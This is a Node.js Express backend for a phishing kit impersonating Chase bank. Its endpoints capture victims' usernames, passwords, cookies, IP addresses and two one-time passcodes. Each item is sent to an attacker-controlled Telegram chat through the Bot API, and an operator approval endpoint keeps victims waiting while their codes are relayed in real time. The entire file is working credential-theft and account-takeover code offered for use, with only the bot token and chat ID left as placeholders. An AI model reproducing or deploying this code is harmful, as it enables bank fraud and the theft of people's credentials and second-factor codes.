const express = require('express');
const fetch = require('node-fetch'); // Used to make HTTP calls to Telegram API
const app = express();

app.use(express.json());

// In-memory session tracking for multi-step flows
const sessions = {};

// CONFIGURATION (Normally loaded from environment variables)
const TELEGRAM_BOT_TOKEN = 'YOUR_BOT_TOKEN_HERE';
const TELEGRAM_CHAT_ID = 'YOUR_CHAT_ID_HERE';

// Helper function to push data straight to the attacker's Telegram chat
async function sendToTelegram(message) {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    try {
        await fetch(url, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'Markdown'
            })
        });
    } catch (err) {
        console.error('Failed to notify Telegram:', err);
    }
}

// --- VICTIM API ENDPOINTS ---

// Step 1: Capture Username, Password, IP, and Cookies
app.post('/api/step1', async (req, res) => {
    const { username, password, cookies, ip } = req.body;
    const sessionId = 'sess_' + Math.random().toString(36).substring(2, 15);
    
    sessions[sessionId] = {
        sessionId,
        username,
        password,
        ip: ip || req.ip,
        status: 'pending'
    };

    // Forward immediately to Telegram
    await sendToTelegram(
        `🚨 *New Chase Hit - Step 1*\n\n` +
        `👤 *Username:* \`${username}\`\n` +
        `🔑 *Password:* \`${password}\`\n` +
        `🌐 *IP Address:* \`${ip}\`\n` +
        `🍪 *Cookies:* \`${cookies}\``
    );

    res.json({ success: true, sessionId });
});

// Step 2: Capture Confirm Password / Identity verification
app.post('/api/step2', async (req, res) => {
    const { sessionId, confirmPassword } = req.body;
    if (!sessions[sessionId]) return res.json({ success: false, message: 'Invalid session' });

    sessions[sessionId].confirmPassword = confirmPassword;

    await sendToTelegram(
        `🔄 *Chase Hit - Step 2 (Confirm Pass)*\n` +
        `🆔 *Session:* \`${sessionId}\`\n` +
        `🔐 *Confirm Password:* \`${confirmPassword}\``
    );

    res.json({ success: true });
});

// Step 3: Capture First OTP Code
app.post('/api/step3', async (req, res) => {
    const { sessionId, otp1 } = req.body;
    if (!sessions[sessionId]) return res.json({ success: false, message: 'Invalid session' });

    sessions[sessionId].otp1 = otp1;

    await sendToTelegram(
        `📱 *Chase Hit - OTP 1 Captured*\n` +
        `🆔 *Session:* \`${sessionId}\`\n` +
        `🔢 *Code 1:* \`${otp1}\``
    );

    res.json({ success: true });
});

// Step 4: Capture Second OTP Code and put user into waiting state
app.post('/api/step4', async (req, res) => {
    const { sessionId, otp2 } = req.body;
    if (!sessions[sessionId]) return res.json({ success: false, message: 'Invalid session' });

    sessions[sessionId].otp2 = otp2;
    sessions[sessionId].readyForApproval = true;

    await sendToTelegram(
        `📱 *Chase Hit - OTP 2 Captured (Final)*\n` +
        `🆔 *Session:* \`${sessionId}\`\n` +
        `🔢 *Code 2:* \`${otp2}\`\n\n` +
        `⏳ _User is now staring at the "Waiting for Admin Approval" screen._`
    );

    res.json({ success: true });
});

// Polling endpoint for the frontend client
app.get('/api/approval-status/:sessionId', (req, res) => {
    const session = sessions[req.params.sessionId];
    if (!session) return res.json({ status: 'not_found' });
    res.json({ status: session.status });
});

// --- OPERATOR / ADMIN ENDPOINTS ---
// (In Telegram-backed kits, the operator often triggers approval directly 
// via a Telegram Inline Keyboard button callback instead of a web dashboard, 
// but here is the manual API equivalent)

app.post('/api/admin/approve', async (req, res) => {
    const { sessionId } = req.body;
    if (sessions[sessionId]) {
        sessions[sessionId].status = 'approved';
        await sendToTelegram(`✅ *Session Approved by Operator:* \`${sessionId}\``);
        res.json({ success: true });
    } else {
        res.json({ success: false, message: 'Session not found' });
    }
});

app.listen(3000, () => console.log('Telegram-backed kit running on port 3000'));
